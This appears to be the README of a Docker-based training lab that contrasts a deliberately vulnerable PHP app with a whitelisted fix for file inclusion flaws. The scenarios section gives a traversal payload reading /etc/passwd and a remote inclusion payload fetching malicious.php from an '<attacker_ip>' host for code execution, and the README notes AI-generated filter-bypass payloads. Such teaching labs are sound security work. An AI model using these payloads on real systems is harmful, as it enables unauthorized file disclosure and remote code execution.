InclusionLab: AI-Assisted LFI & RFI Simulation Lab

InclusionLab is a secure, containerized environment designed to simulate, analyze, and mitigate Local File Inclusion (LFI) and Remote File Inclusion (RFI) vulnerabilities. This project demonstrates the transition from a vulnerable PHP architecture to a secured, whitelisted implementation, enhanced by AI-driven attack and defense analysis.

🚀 Overview
Web applications often suffer from file inclusion vulnerabilities due to improper input validation. This project provides a "Dual-Mode" lab to study these risks safely.

Key Features

Vulnerable Mode: A PHP environment that allows directory traversal and remote script execution to demonstrate system compromise.


Secure Mode: A patched version utilizing strict whitelisting and realpath checks to block malicious inclusions.


AI Integration: Leverages AI APIs (Gemini, OpenAI, Groq) for automated payload generation and intelligent code remediation.


Containerized Setup: Fully automated deployment using Docker and Docker Compose for environment isolation.

🛠️ Tech Stack

Virtualization: VirtualBox / VMware (Kali Linux) 


Containerization: Docker, Docker Compose 


Backend: PHP 7.4, Apache2 


Attack Tools: Burp Suite, Curl, Python3 (SimpleHTTPServer) 


AI: Gemini API / Groq / OpenAI 

🧪 Simulation Scenarios
1. Local File Inclusion (LFI)

Goal: Access sensitive system files.


Payload: ?page=../../../../etc/passwd 


Result: Successfully retrieved the container’s /etc/passwd file in vulnerable mode.

2. Remote File Inclusion (RFI)

Goal: Achieve Remote Code Execution (RCE).


Payload: ?page=http://<attacker_ip>:8000/malicious.php 


Result: Executed remote system commands (e.g., id) on the target server.

🤖 AI Contribution
We integrated AI to enhance both offensive and defensive workflows:


Offense: Generated evasive payloads to test filter bypasses.


Defense: Analyzed vulnerable source code to generate secure whitelisting patches.


Automation: Created startup and cleanup scripts for the lab environment.

📦 Installation & Usage
Clone the repository:

Bash
git clone https://github.com/your-username/InclusionLab.git
cd InclusionLab
Start the lab:

Bash
docker-compose up -d --build
Access the applications:


Vulnerable: http://localhost:8080 


Secured: http://localhost:8082
